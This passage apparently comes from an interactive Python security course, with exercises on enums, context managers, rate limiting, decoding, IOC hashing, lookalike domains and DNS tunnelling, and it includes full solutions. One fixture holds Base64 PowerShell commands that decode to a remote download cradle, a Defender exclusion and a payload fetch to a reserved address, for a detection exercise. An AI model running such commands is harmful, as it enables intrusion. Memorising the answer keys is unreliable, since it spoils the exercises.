- a dataclass `Case` with `number` (int), `title` (str), `status` (starts as `Status.NEW`) and `notes` (a list that starts empty)
- a method `advance()` that moves to the next status and raises `ValueError("already closed")` from `CLOSED`

## starter

```python starter
from dataclasses import dataclass, field
from enum import Enum


class Status(Enum):
    NEW = 1


@dataclass
class Case:
    number: int
    title: str
```

## solution

```python solution
from dataclasses import dataclass, field
from enum import Enum


class Status(Enum):
    NEW = 1
    OPEN = 2
    CLOSED = 3


@dataclass
class Case:
    number: int
    title: str
    status: Status = Status.NEW
    notes: list = field(default_factory=list)

    def advance(self):
        if self.status is Status.CLOSED:
            raise ValueError("already closed")
        self.status = Status(self.status.value + 1)
```

```python tail
_a = Case(7, "Odd login")
_b = Case(7, "Odd login")
print(_a == _b, _a.status, _a.status.name)
_a.notes.append("called ana")
print(_b.notes)
_a.advance()
print(_a)
_a.advance()
try:
    _a.advance()
except ValueError as _e:
    print(_e)
print([s.name for s in Status], Status(2), Status["NEW"].value)
```

## hints

- Dataclass fields are written `name: type`, with an optional `= default`.
- A list default needs `field(default_factory=list)`, so that each case gets its own.
- `Status(2)` looks a member up by value.
- Compare enum members with `is`.

## debrief

An enum turns a typo such as `"clsoed"` into an error on the spot, rather than a case that silently never closes. Dataclasses do the same for boilerplate: less to type, less to get wrong.

## check

- case main: Equality, separate notes and every status

@@@ level py-40
title: Always clean up
act: 4
concepts: custom exceptions, with, __enter__, __exit__
read: python-errors, python-classes

## brief

Evidence must be sealed when you finish with it, even if something goes wrong. Write:

- `EvidenceError`, your own exception, a child of `Exception`
- `EvidenceBag(label)`, for use with `with`:
  - on entering, print `open <label>` and hand back the bag
  - `add(item)` stores an item, or raises `EvidenceError("bag is sealed")` once the `with` block has ended
  - on leaving, print `sealed <label>: <n> items`, even after an error
  - do not swallow errors from inside the block

## starter

```python starter
class EvidenceError(Exception):
    pass


class EvidenceBag:
    def __init__(self, label):
        self.label = label
        self.items = []

    def add(self, item):
        self.items.append(item)
```

## solution

```python solution
class EvidenceError(Exception):
    pass


class EvidenceBag:
    def __init__(self, label):
        self.label = label
        self.items = []
        self.sealed = False

    def __enter__(self):
        print(f"open {self.label}")
        return self

    def __exit__(self, kind, error, trace):
        self.sealed = True
        print(f"sealed {self.label}: {len(self.items)} items")
        return False

    def add(self, item):
        if self.sealed:
            raise EvidenceError("bag is sealed")
        self.items.append(item)
```

```python tail
with EvidenceBag("A1") as _bag:
    _bag.add("disk.img")
    _bag.add("memory.raw")
try:
    _bag.add("late.txt")
except EvidenceError as _e:
    print("refused:", _e)
try:
    with EvidenceBag("B2") as _bag:
        _bag.add("usb.img")
        raise OSError("disk unplugged")
except OSError as _e:
    print("error reached us:", _e)
print(issubclass(EvidenceError, Exception))
```

## hints

- `__enter__` returns whatever goes after `as`.
- `__exit__(self, kind, error, trace)` always runs. The three values are `None` when all went well.
- Returning `True` from `__exit__` hides the error. Return `False` or nothing.
- Set a flag on leaving, and check it in `add`.

## debrief

`with open(...)` works the same way, which is why the file is closed even when your code fails. Your own exception type lets callers catch your errors without catching everyone else's.

## check

- case main: A clean exit, a late item and a crash

@@@ level py-82
title: Call me when it happens
act: 4
concepts: functions as values, dictionaries of lists
read: python-functions, python-classes

## brief

Write a class `EventBus` that lets one part of a program react to another:

- `on(name, handler)` remembers a function to call for that event
- `emit(name, value)` calls every handler for that event **in the order they were added**, passing `value`, and returns a list of what they gave back
- a handler for `"*"` hears **every** event, after that event's own handlers

An event with no handlers returns an empty list.

## starter

```python starter
class EventBus:
    def __init__(self):
        self.handlers = {}

    def on(self, name, handler):
        pass

    def emit(self, name, value):
        return []
```

## solution

```python solution
class EventBus:
    def __init__(self):
        self.handlers = {}

    def on(self, name, handler):
        self.handlers.setdefault(name, []).append(handler)

    def emit(self, name, value):
        chosen = self.handlers.get(name, []) + self.handlers.get("*", [])
        return [handler(value) for handler in chosen]
```

```python tail
bus = EventBus()
bus.on("login", lambda user: f"welcome {user}")
bus.on("login", lambda user: f"log {user}")
bus.on("*", lambda value: f"seen {value}")
print(bus.emit("login", "ana"))
print(bus.emit("logout", "ben"))
other = EventBus()
print(other.emit("login", "cat"))
other.on("login", str.upper)
print(other.emit("login", "cat"), len(bus.emit("login", "dan")))
```

## hints

- A function is a value. You can put it in a list without calling it: leave off the brackets.
- `self.handlers.setdefault(name, []).append(handler)` stores it.
- To call each one: `[handler(value) for handler in chosen]`.

## debrief

Detection tools are built like this. A parser sends out events, and rules listen for the ones they care about. New rules can be added without touching the parser.

## check

- case main: Several handlers on two buses

@@@ level py-83
title: Tokens in a bucket
act: 4
concepts: classes, state over time, min()
read: python-classes

## brief

A **rate limiter** stops anyone asking too often. Picture a bucket of tokens: each request takes one, and the bucket fills up again slowly.

Write `Bucket(size, per_second)`:

- it starts full, with `size` tokens
- `allow(now)` first adds `per_second` tokens for each second since the last call, never going above `size`
- if there is at least 1 token, it takes one and returns `True`. Otherwise it returns `False`

`now` is a time in seconds. The first call only starts the clock.

## starter

```python starter
class Bucket:
    def __init__(self, size, per_second):
        self.size = size
        self.per_second = per_second

    def allow(self, now):
        return True
```

## solution

```python solution
class Bucket:
    def __init__(self, size, per_second):
        self.size = size
        self.per_second = per_second
        self.tokens = size
        self.last = None

    def allow(self, now):
        if self.last is not None:
            self.tokens = min(self.size, self.tokens + (now - self.last) * self.per_second)
        self.last = now
        if self.tokens >= 1:
            self.tokens -= 1
            return True
        return False
```

```python tail
bucket = Bucket(2, 1)
print([bucket.allow(t) for t in (100, 100, 100, 101, 101)])
print([bucket.allow(t) for t in (200, 200, 200)])
slow = Bucket(1, 0.5)
print([slow.allow(t) for t in (0, 1, 2, 3, 4)])
```

## hints

- Keep two things between calls: how many tokens there are, and when you last looked.
- Refill first: the seconds that have passed, times `per_second`.
- `min(self.size, ...)` stops the bucket overflowing.
- Move the clock on every call, even when the answer is `False`.

## debrief

Most big websites use this idea. A short burst is fine, a steady flood is not, and nobody has to store a list of every request.

## check

- case main: Bursts, waits and a slow bucket

@@@ level py-41
title: One at a time
act: 4
concepts: yield, generators, lazy evaluation
read: python-generators

## brief

A log can be bigger than memory, so handle it one line at a time. Write two **generators**:

- `failures(lines)` yields the user name from each line shaped `FAIL <user>` and skips the rest
- `batches(items, size)` yields lists of up to `size` items, including a short last one

Neither may read ahead further than it has to: the checker feeds them an endless source.

## starter

```python starter
def failures(lines):
    return [line.split()[1] for line in lines if line.startswith("FAIL ")]


def batches(items, size):
    yield list(items)
```

## solution

```python solution
def failures(lines):
    for line in lines:
        if line.startswith("FAIL "):
            yield line.split()[1]


def batches(items, size):
    batch = []
    for item in items:
        batch.append(item)
        if len(batch) == size:
            yield batch
            batch = []
    if batch:
        yield batch
```

```python tail
_read = 0


def _endless():
    global _read
    while True:
        _read += 1
        if _read > 500:
            raise RuntimeError("read too far ahead: use yield")
        yield f"FAIL user{_read}" if _read % 2 else f"OK user{_read}"


_stream = batches(failures(_endless()), 3)
print(next(_stream))
print(next(_stream))
print("lines read:", _read)
print(list(batches([1, 2, 3, 4, 5], 2)), list(batches([], 2)), list(batches("ab", 2)))
print(list(failures(["OK ana", "FAIL root", "FAILED x"])))
```

## hints

- `yield` hands one value to the caller and pauses until the next is wanted.
- A function with `yield` in it returns a generator. It does not run until you loop over it.
- Fill a list. When it reaches `size`, yield it and start a **new** list.
- After the loop, yield what is left, if anything.

## debrief

Generators chain like shell pipes: each stage pulls one item from the stage before. Memory use stays flat whether the log has ten lines or ten billion.

## check

- case main: An endless log, in batches
- require /yield/: Use yield so that lines are handled one at a time.

@@@ level py-42
title: Try again
act: 4
concepts: decorators, *args, closures
read: python-decorators

## brief

A decorator wraps a function to add behaviour. Write `retry(times)`, used like this:

```python
@retry(3)
def fetch(url):
    ...
```

- call the function, and return its result if it works
- on `ConnectionError`, print `attempt 1 failed: <error>` and try again, up to `times` attempts
- if the last attempt fails, print its line too, then let the error through
- any other error goes straight through

Arguments, return value and `__name__` must survive the wrapping.

## starter

```python starter
from functools import wraps


def retry(times):
    def decorate(function):
        return function
    return decorate
```

## solution

```python solution
from functools import wraps


def retry(times):
    def decorate(function):
        @wraps(function)
        def wrapper(*args, **kwargs):
            for attempt in range(1, times + 1):
                try:
                    return function(*args, **kwargs)
                except ConnectionError as error:
                    print(f"attempt {attempt} failed: {error}")
                    if attempt == times:
                        raise
        return wrapper
    return decorate
```

```python tail
_calls = []


@retry(3)
def _fetch(host, port=80):
    _calls.append(host)
    if len(_calls) < 3:
        raise ConnectionError("timed out")
    return f"{host}:{port} ok"


print(_fetch("web01", port=8080))
print(len(_calls), _fetch.__name__)


@retry(2)
def _down():
    raise ConnectionError("refused")


try:
    _down()
except ConnectionError as _e:
    print("gave up:", _e)


@retry(5)
def _broken():
    raise KeyError("bug")


try:
    _broken()
except KeyError as _e:
    print("not retried:", _e)
```

## hints

- There are three layers: `retry(times)` returns `decorate`, which returns `wrapper`.
- `wrapper(*args, **kwargs)` accepts anything and passes it on.
- `return function(*args, **kwargs)` inside the `try` ends the loop on success.
- A bare `raise` inside `except` throws the same error again.
- `@wraps(function)` keeps the original name.

## debrief

Retry only the errors that might fix themselves. Retrying a `KeyError` just repeats a bug more slowly. In production, wait a little longer between each attempt so a struggling server can recover.

## check

- case main: A recovery, a give-up and a bug

@@@ level py-43
title: Forget the oldest
act: 4
concepts: classes, OrderedDict, cache design
read: python-structures, python-classes

## brief

Looking up the same address twice is a waste. Write `Cache(size)`, which remembers the `size` most recently **used** answers:

- `get(key)` returns the stored value, or `None`
- `put(key, value)` stores or replaces a value. When there are too many, drop the one used longest ago.
- both `get` (when it finds something) and `put` count as using a key
- `hits` and `misses` count calls to `get`

## starter

```python starter
class Cache:
    def __init__(self, size):
        self.size = size
        self.data = {}
        self.hits = 0
        self.misses = 0

    def get(self, key):
        return self.data.get(key)

    def put(self, key, value):
        self.data[key] = value
```

## solution

```python solution
from collections import OrderedDict


class Cache:
    def __init__(self, size):
        self.size = size
        self.data = OrderedDict()
        self.hits = 0
        self.misses = 0

    def get(self, key):
        if key not in self.data:
            self.misses += 1
            return None
        self.hits += 1
        self.data.move_to_end(key)
        return self.data[key]

    def put(self, key, value):
        self.data[key] = value
        self.data.move_to_end(key)
        if len(self.data) > self.size:
            self.data.popitem(last=False)
```

```python tail
_c = Cache(2)
_c.put("web01", "10.0.4.1")
_c.put("db01", "10.0.4.2")
print(_c.get("web01"))
_c.put("cam01", "10.0.4.3")
print(_c.get("db01"), _c.get("web01"), _c.get("cam01"))
_c.put("web01", "10.0.4.9")
_c.put("new01", "10.0.4.4")
print(_c.get("cam01"), _c.get("web01"), _c.get("new01"))
print(_c.hits, _c.misses)
```

## hints

- A dict remembers the order keys were added. The oldest is at the front.
- `OrderedDict.move_to_end(key)` marks a key as the newest.
- `popitem(last=False)` removes the oldest entry.
- With a plain dict, `value = d.pop(key)` then `d[key] = value` does the same as moving it to the end.

## debrief

This is an LRU cache, a favourite interview question. For a plain function, `functools.lru_cache` gives you one in a single line. DNS resolvers, browsers and processors all use the same idea.

## check

- case main: Reads and writes keep keys fresh

@@@ level py-44
title: Break it on purpose
act: 4
concepts: assert, testing, edge cases
read: python-testing
tail: secret

## brief

This time you write the **tests**. `defang(url)` should:

- change `http` at the **start** to `hxxp` (so `https` becomes `hxxps`)
- change **every** `.` to `[.]`
- leave the path's capital letters alone

Write `check(defang)`. It receives a version of the function and uses `assert` to prove that it behaves.

The checker passes in one correct version and four broken ones. Your tests must let the good one through and catch every broken one.

## starter

```python starter
def check(defang):
    assert defang("http://a.example") == "hxxp://a[.]example"
```

## solution

```python solution
def check(defang):
    assert defang("http://a.example") == "hxxp://a[.]example"
    assert defang("https://a.example/x") == "hxxps://a[.]example/x"
    assert defang("http://a.b.example/x.php") == "hxxp://a[.]b[.]example/x[.]php"
    assert defang("http://a.example/Go") == "hxxp://a[.]example/Go"
    assert defang("http://a.example/?u=http") == "hxxp://a[.]example/?u=http"
```

```python tail
def _good(url):
    if url.startswith("http"):
        url = "hxxp" + url[4:]
    return url.replace(".", "[.]")


_versions = [
    ("the correct version", _good),
    ("broken: first dot only", lambda url: "hxxp" + url[4:].replace(".", "[.]", 1)),
    ("broken: loses capitals", lambda url: _good(url).lower()),
    ("broken: changes http anywhere", lambda url: url.replace("http", "hxxp").replace(".", "[.]")),
    ("broken: forgets https", lambda url: _good(url).replace("hxxps", "https")),
]
for _name, _version in _versions:
    try:
        check(_version)
        print(_name, "-> passed")
    except AssertionError:
        print(_name, "-> caught")
```

## hints

- `assert test` does nothing when the test is true and raises `AssertionError` when it is not.
- Read the four broken names in the output. Each one needs an example that shows the fault.
- One URL can hold several dots, a capital letter in the path, or `http` later on.
- If the correct version is caught, one of your expected answers is wrong.

## debrief

Good tests are aimed at likely mistakes, not at the easy case. Breaking code on purpose to see whether the tests notice is called mutation testing. At work, use `pytest`: the same `assert`, with better reports.

## check

- case main: One good version, four broken ones
- require /assert/: Use assert to test the function.

@@@ level py-45
title: Shortest way in
act: 4
concepts: graphs, breadth-first search, deque
read: python-structures

## brief

`links` maps each machine to the machines it can log in to. An intruder has one of them. How few hops do they need to reach the target?

Write `shortest_path(links, start, goal)`:

- return the list of machines from `start` to `goal`, both included, with the fewest hops
- when two paths tie, prefer the one that uses machines listed earlier
- return `None` when there is no way through

Machines can link back to each other, so remember where you have been.

## starter

```python starter
from collections import deque


def shortest_path(links, start, goal):
    queue = deque([[start]])
    seen = {start}
    return None
```

## solution

```python solution
from collections import deque


def shortest_path(links, start, goal):
    queue = deque([[start]])
    seen = {start}
    while queue:
        path = queue.popleft()
        if path[-1] == goal:
            return path
        for machine in links.get(path[-1], []):
            if machine not in seen:
                seen.add(machine)
                queue.append(path + [machine])
    return None
```

```python tail
_links = {
    "laptop": ["print01", "files01"],
    "print01": ["laptop", "files01"],
    "files01": ["backup01", "app01"],
    "backup01": ["dc01"],
    "app01": ["db01", "dc01"],
    "db01": ["app01"],
}
print(shortest_path(_links, "laptop", "dc01"))
print(shortest_path(_links, "print01", "db01"))
print(shortest_path(_links, "dc01", "laptop"))
print(shortest_path(_links, "laptop", "laptop"))
```

## hints

- Take the oldest path from the queue with `popleft()`. Shorter paths are always handled first.
- `path[-1]` is where that path has got to.
- For each unseen neighbour, add a new path: `path + [machine]`.
- `links.get(machine, [])` copes with machines that link to nothing.

## debrief

Breadth-first search explores in rings, so the first path to arrive is the shortest. Tools that map attack paths through Active Directory ask the same question of a much larger graph.

## check

- case main: Loops, ties and a dead end

@@@ level py-13
title: Unwrap the payload
act: 5
concepts: base64, bytes.decode(), UTF-16LE
read: python-encoding

## brief

Attackers love `powershell.exe -EncodedCommand`: the command is Base64, so a quick look at the process list shows gibberish. `cmdlines.txt` holds process IDs and command lines from an endpoint.

PowerShell encodes the command as **UTF-16LE** before Base64, so decode with `base64.b64decode(...)` then `.decode("utf-16-le")`. For every line that uses `-enc` or `-EncodedCommand` (any letter case), print the PID and the decoded command:

```text
PID 4120: IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.50/stage2.ps1')
```

The encoded value is the word straight after the flag. Lines without the flag are skipped.

## files

```file cmdlines.txt
3880 C:\Windows\explorer.exe
4120 powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA1ADAALwBzAHQAYQBnAGUAMgAuAHAAcwAxACcAKQA=
4188 C:\Program Files\Mozilla Firefox\firefox.exe -contentproc
4302 powershell.exe -ExecutionPolicy Bypass -EncodedCommand QQBkAGQALQBNAHAAUAByAGUAZgBlAHIAZQBuAGMAZQAgAC0ARQB4AGMAbAB1AHMAaQBvAG4AUABhAHQAaAAgAEMAOgBcAFUAcwBlAHIAcwBcAFAAdQBiAGwAaQBjAA==
4410 powershell.exe -File C:\Scripts\backup.ps1
```

```file cmdlines.txt case=shouty
5001 POWERSHELL.EXE -NoP -ENC dwBoAG8AYQBtAGkAIAAvAGEAbABsAA==
5002 pwsh -NonInteractive -encodedcommand SQBuAHYAbwBrAGUALQBXAGUAYgBSAGUAcQB1AGUAcwB0ACAAaAB0AHQAcAA6AC8ALwAxADkAOAAuADUAMQAuADEAMAAwAC4AMgAwAC8AcwB2AGMALgBlAHgAZQAgAC0ATwB1AHQARgBpAGwAZQAgACQAZQBuAHYAOgBUAEUATQBQAFwAcwB2AGMALgBlAHgAZQA=
5003 notepad.exe C:\enc\notes.txt
```

## starter

```python starter
import base64

with open("cmdlines.txt") as f:
    for line in f:
        pid, command = line.strip().split(" ", 1)
        words = command.split()
        # Find -enc / -EncodedCommand, decode the next word, print it.
```

## solution

```python solution
import base64

FLAGS = {"-enc", "-encodedcommand"}

with open("cmdlines.txt") as f:
    for line in f:
        pid, command = line.strip().split(" ", 1)
        words = command.split()
        for i, word in enumerate(words[:-1]):
            if word.lower() in FLAGS:
                decoded = base64.b64decode(words[i + 1]).decode("utf-16-le")
                print(f"PID {pid}: {decoded}")
                break
```

## hints

- Compare flags in lower case: `word.lower() in {"-enc", "-encodedcommand"}`.
- `enumerate(words)` gives each word with its position, so the value is `words[i + 1]`.
- `base64.b64decode(text)` returns bytes; `.decode("utf-16-le")` turns PowerShell's encoding back into text.
- A path such as `C:\enc\notes.txt` contains "enc" but is not the flag: match whole words.

## debrief

PowerShell accepts any unambiguous prefix of a parameter, so `-e`, `-en`, `-enc` and `-EncodedCommand` all work. Real detections match all of them, and also look at what the decoded script does: here, a download cradle and a Defender exclusion, both classic first steps of an intrusion.

## check

- case main: The sample process list
- case shouty: Odd capitalisation and a decoy path

@@@ level py-14
title: Single-byte XOR
act: 5
concepts: bytes.fromhex(), XOR, brute force
read: python-encoding

## brief

A malware sample hides its configuration behind **single-byte XOR**: every byte of the secret was XORed with the same key byte. XOR undoes itself, so XORing again with the right key gives the original text back.

`blob.hex` holds the hidden bytes as hex. Try every key from 1 to 255 and print the one whose result starts with `flag{`:

```text
key=0x5a flag{xor_is_not_encryption}
```

Print the key as two lower-case hex digits.

## files

```file blob.hex
3c363b3d212235280533290534352e053f343928232a2e33353427
```

```file blob.hex case=second
a5afa2a4b8acada69ca1bab7a69ca8a6bab09ca5a2afaf9ca5a2b0b7be
```

## starter

```python starter
with open("blob.hex") as f:
    data = bytes.fromhex(f.read().strip())

for key in range(1, 256):
    # XOR every byte of data with key and check the result.
    pass
```

## solution

```python solution
with open("blob.hex") as f:
    data = bytes.fromhex(f.read().strip())

for key in range(1, 256):
    plain = bytes(b ^ key for b in data)
    if plain.startswith(b"flag{"):
        print(f"key=0x{key:02x} {plain.decode()}")
        break
```

## hints

- `b ^ key` XORs one byte (a number from 0 to 255) with the key.
- `bytes(b ^ key for b in data)` builds the whole result.
- Compare bytes with bytes: `plain.startswith(b"flag{")`.
- `f"{key:02x}"` prints a number as two hex digits.

## debrief

Single-byte XOR is obfuscation, not encryption: 255 guesses always break it, and known text like `flag{`, `http` or `MZ` gives the key away immediately. Real secrets need a real cipher from a vetted library such as `cryptography`.

## check

- case main: The first sample
- case second: Another sample, another key

@@@ level py-84
title: Shifted letters
act: 5
concepts: ord(), chr(), brute force
read: python-strings, python-encoding

## brief

One of the oldest codes moves every letter along the alphabet by the same amount, and wraps round from `z` to `a`. There are only 25 shifts, so try them all.

Write `crack(text, word)`. Return the pair `(shift, message)` for the first shift from 1 to 25 that makes `word` appear in the message, or `None` if none does.

- Undo a shift of 3 by moving each letter **back** 3 places.
- Keep capitals as capitals. Leave everything that is not a letter alone.
- Look for `word` without caring about capitals.

## starter

```python starter
def unshift(text, shift):
    out = ""
    for char in text:
        out += char
    return out


def crack(text, word):
    return None
```

## solution

```python solution
def unshift(text, shift):
    out = ""
    for char in text:
        if "a" <= char <= "z":
            out += chr((ord(char) - ord("a") - shift) % 26 + ord("a"))
        elif "A" <= char <= "Z":
            out += chr((ord(char) - ord("A") - shift) % 26 + ord("A"))
        else:
            out += char
    return out


def crack(text, word):
    for shift in range(1, 26):
        message = unshift(text, shift)
        if word.lower() in message.lower():
            return shift, message
    return None
```

```python tail
print(crack("Phhw dw grfn 7, eulqj wkh nhb.", "key"))
print(crack("Uryyb, Jbeyq!", "world"))
print(crack("nothing to see", "password"))
```

## hints

- `ord("a")` is a letter's number, and `chr()` turns a number back into a letter.
- Take the number of `a` away first, so `a` is 0 and `z` is 25.
- `% 26` wraps round. In Python, `-1 % 26` is 25, which is just what you need.

## debrief

Malware still uses this, usually with a shift of 13. It is not there to stop you. It is there to stop a scanner that only looks for the plain word.

## check

- case main: Three messages

@@@ level py-15
title: IOC sweep
act: 5
concepts: hashlib, os.listdir(), reading bytes
read: python-hashing, python-files

## brief

Threat intelligence sent a list of SHA-256 hashes for known malware (`iocs.txt`, one `hash name` pair per line). Hash every file in the `samples` folder and report the matches, in filename order:

```text
MATCH invoice.exe Dropper.Kestrel
1 of 3 files matched
```

Open files in binary mode (`"rb"`) so the hash covers the exact bytes.

## files

```file iocs.txt
5e9d58655391d8d396ccdb28dda6c21474bcfe8366b5cc5ea32b370f112207e4 Dropper.Kestrel
bcc16bda3acf6411c0a8e48f219ac4b28f7c6b82ae9f4963c741d50549a91014 Loader.Packed
```

```file samples/invoice.exe
MZ-fake-dropper stage=1 c2=203.0.113.50
```

```file samples/cleanup.sh
#!/bin/sh
echo benign maintenance task
```

```file samples/report.pdf
quarterly-report.pdf placeholder
```

```file samples/update.exe case=wider
MZ-fake-loader packer=upx
```

```file samples/invoice2.exe case=wider
MZ-fake-dropper stage=1 c2=198.51.100.20
```

```file samples/a-copy.exe case=wider
MZ-fake-dropper stage=1 c2=203.0.113.50
```

## starter

```python starter
import hashlib
import os

iocs = {}
with open("iocs.txt") as f:
    for line in f:
        digest, name = line.split()
        iocs[digest] = name

for filename in sorted(os.listdir("samples")):
    path = os.path.join("samples", filename)
    # Hash the file and look the digest up in iocs.
```

## solution

```python solution
import hashlib
import os

iocs = {}
with open("iocs.txt") as f:
    for line in f:
        digest, name = line.split()
        iocs[digest] = name

files = sorted(os.listdir("samples"))
matched = 0
for filename in files:
    path = os.path.join("samples", filename)
    with open(path, "rb") as sample:
        digest = hashlib.sha256(sample.read()).hexdigest()
    if digest in iocs:
        print(f"MATCH {filename} {iocs[digest]}")
        matched += 1

print(f"{matched} of {len(files)} files matched")
```

## hints

- `hashlib.sha256(data).hexdigest()` gives the hash as lower-case hex.
- `open(path, "rb").read()` returns bytes, which is what `sha256` wants.
- Look the digest up in the dictionary with `digest in iocs`.

## debrief

Hash matching is exact: change one byte (as the second dropper in the hidden case does) and the hash no longer matches. That is why IOC hashes catch copies of known files but miss anything recompiled, and why detection also needs behaviour-based rules.

## check

- case main: The sample folder
- case wider: More samples, including a near-copy

@@@ level py-16
title: Password policy
act: 5
concepts: str methods, any(), lists of reasons
read: python-strings, python-functions

## brief

Write `check_password(password, banned)`. It returns a **list** of the rules the password breaks, in this order (an empty list means the password is acceptable):

1. `"too short"`: fewer than 12 characters
2. `"no uppercase"`, `"no lowercase"`, `"no digit"`
3. `"no symbol"`: no character that is not a letter or digit
4. `"banned"`: the password, in lower case, appears in `banned`

The checker calls your function with several passwords and a small banned list.

## starter

```python starter
def check_password(password, banned):
    problems = []
    # Add each broken rule to problems, in the order given.
    return problems
```

## solution

```python solution
def check_password(password, banned):
    problems = []
    if len(password) < 12:
        problems.append("too short")
    if not any(c.isupper() for c in password):
        problems.append("no uppercase")
    if not any(c.islower() for c in password):
        problems.append("no lowercase")
    if not any(c.isdigit() for c in password):
        problems.append("no digit")
    if all(c.isalnum() for c in password):
        problems.append("no symbol")
    if password.lower() in banned:
        problems.append("banned")
    return problems
```

```python tail
banned = {"password123!", "winter2025!", "letmein"}
for pw in ["Tr0ub4dor&3xyz", "short1!", "alllowercase123!", "ALLUPPER123!", "NoDigitsHere!!", "NoSymbols12345", "Password123!", "Winter2025!", "", "correct horse battery staple"]:
    print(repr(pw), check_password(pw, banned))
```

## hints

- `any(c.isupper() for c in password)` is `True` if at least one character is upper case.
- A symbol is any character where `c.isalnum()` is `False`; spaces count.
- Compare `password.lower()` with the banned list, so `Winter2025!` matches `winter2025!`.

## debrief

Current guidance (NIST SP 800-63B) actually favours length and a banned-password list over composition rules: `correct horse battery staple` fails two of these checks but is far stronger than `Winter2025!`, which passes most of them. Breached-password lists catch what composition rules miss.

## check

- case main: Checks every password

@@@ level py-85
title: Almost the right name
act: 5
concepts: comparing text, functions, lookalike domains
read: python-strings, malware-iocs

## brief

Criminals register names that are **one mistake away** from a real one. Write `one_edit(a, b)`. It returns `True` when you can turn `a` into `b` with exactly one of these:

- change one character
- add one character
- remove one character

Two names that are the same return `False`. Then `domains.txt` is checked for you, and the lookalikes of `kestrel.example` are printed.

## files

```file domains.txt
kestrel.example
kestre1.example
kestrell.example
kestel.example
kes-trel.example
kestler.example
falcon.example
```

```file domains.txt case=edges
xkestrel.example
kestrel.exampl
kestrel.example2
estrel.example
kestrel.exampel
```

## starter

```python starter
def one_edit(a, b):
    return False


with open("domains.txt") as f:
    for name in f.read().split():
        if one_edit(name, "kestrel.example"):
            print(name)
```

## solution

```python solution
def one_edit(a, b):
    if a == b or abs(len(a) - len(b)) > 1:
        return False
    i = 0
    while i < min(len(a), len(b)) and a[i] == b[i]:
        i += 1
    if len(a) == len(b):
        return a[i + 1:] == b[i + 1:]
    if len(a) > len(b):
        return a[i + 1:] == b[i:]
    return a[i:] == b[i + 1:]


with open("domains.txt") as f:
    for name in f.read().split():
        if one_edit(name, "kestrel.example"):
            print(name)
```

## hints

- If the lengths differ by more than 1, the answer is `False` straight away.
- Walk along both names until they differ. That is where the one mistake must be.
- After that point, the rest has to match. Skip a character in both names (a change), or only in the longer one.

## debrief

Swapping two letters, as in `kestler`, counts as two changes here, so it slips through. Real tools count a swap as one mistake, and also know that `1` looks like `l`.

## check

- case main: Six other names
- case edges: Mistakes at the very start and end

@@@ level py-86
title: Too much in a name
act: 5
concepts: DNS tunnelling, grouping, sets
read: python-collections, malware-iocs

## brief

Every network lets machines look up names. Attackers use that to smuggle data out: they hide it in the name itself, as in `4a7d9f3e01b2.t.bad.example`.

Each line of `dns.log` is `machine name`. The **parent** is the last two parts of the name, and everything before it is the hidden part. For each machine and parent, count the **different** hidden parts. Print those with at least **4** whose hidden parts are, on average, **longer than 10** characters:

```text
WS-042 bad.example 5 names, average 14.0
```

Sort the lines alphabetically. Names with only two parts have nothing hidden, so skip them.

## files

```file dns.log
WS-042 4a7d9f3e01b2.t.bad.example
WS-042 88c1e07fa9d4.t.bad.example
WS-007 www.kestrel.example
WS-042 0f3b62d7c5ee.t.bad.example
WS-042 0f3b62d7c5ee.t.bad.example
WS-007 mail.kestrel.example
WS-042 91ad44c07b63.t.bad.example
WS-007 vpn.kestrel.example
WS-007 files.kestrel.example
WS-042 e5f0a2b9d816.t.bad.example
WS-042 bad.example
```

```file dns.log case=quiet
WS-001 a-very-long-server-name.cdn.example
WS-001 a-very-long-server-name.cdn.example
WS-001 a-very-long-server-name.cdn.example
WS-001 a-very-long-server-name.cdn.example
WS-002 abcdefghij.cdn.example
WS-002 bcdefghijk.cdn.example
WS-002 cdefghijkl.cdn.example
WS-002 defghijklm.cdn.example
WS-003 abcdefghijk.cdn.example
WS-003 bcdefghijkl.cdn.example
WS-003 cdefghijklm.cdn.example
WS-003 defghijklmn.cdn.example
```

## starter

```python starter
hidden = {}

with open("dns.log") as f:
    for line in f:
        machine, name = line.split()
        parts = name.split(".")
```

## solution

```python solution
hidden = {}

with open("dns.log") as f:
    for line in f:
        machine, name = line.split()
        parts = name.split(".")
        if len(parts) <= 2:
            continue
        parent = ".".join(parts[-2:])
        hidden.setdefault((machine, parent), set()).add(".".join(parts[:-2]))

for (machine, parent), names in sorted(hidden.items()):
    average = sum(len(name) for name in names) / len(names)
    if len(names) >= 4 and average > 10:
        print(f"{machine} {parent} {len(names)} names, average {average:.1f}")
```

## hints

- `parts[-2:]` is the parent, and `parts[:-2]` is the hidden part. Join each with dots.
- Use the pair `(machine, parent)` as the key and a set as the value. A set ignores repeats.
- The average is the total length divided by how many there are.

## debrief

One long name is normal: content networks use them. Hundreds of **different** long names under one parent are not, because nobody types those. The names are the message.

## check

- case main: One machine talks too much
- case quiet: Long but repeated, and just long enough

@@@ level py-46
title: Strings attached
act: 6
concepts: bytes, bytes regex, decode()
read: malware-safety, python-encoding

## brief

Welcome to the malware lab. Every sample here is **made up and harmless**: plain text and hex, reserved addresses and `.example` names. The methods are the real ones.

First look at any sample: the readable text inside it. `sample.hex` holds a file as hex. Print every run of **6 or more** printable characters (byte values 32 to 126), with its position in the file as four hex digits:

```text
0008 loader v2
0020 http://cdn.example/a
```

Finish with `<n> strings`.

## files

```file sample.hex
01029000ff0000036c6f616465722076320007616263009c1f00000000810000
687474703a2f2f63646e2e6578616d706c652f6100fe0274696e792100433a5c
54656d705c6e6f74652e74787400008872756e206576657279203330307307ff
```

```file sample.hex case=edges
73746172747320686572657f3132333435003132333435360a7e207e207e2080
656e64732068657265
```

## starter

```python starter
import re

with open("sample.hex") as f:
    data = bytes.fromhex(f.read())

print(len(data), "bytes")
```

## solution

```python solution
import re

with open("sample.hex") as f:
    data = bytes.fromhex(f.read())

found = list(re.finditer(rb"[ -~]{6,}", data))
for match in found:
    print(f"{match.start():04x} {match.group().decode('ascii')}")
print(len(found), "strings")
```

## hints

- `bytes.fromhex()` ignores spaces and line breaks.
- Patterns work on bytes too, if you put `rb` in front of them.
- In a character class, `[ -~]` covers every printable ASCII character, from space to tilde.
- `re.finditer()` gives match objects: `.start()` is the position, `.group()` the bytes.

## debrief

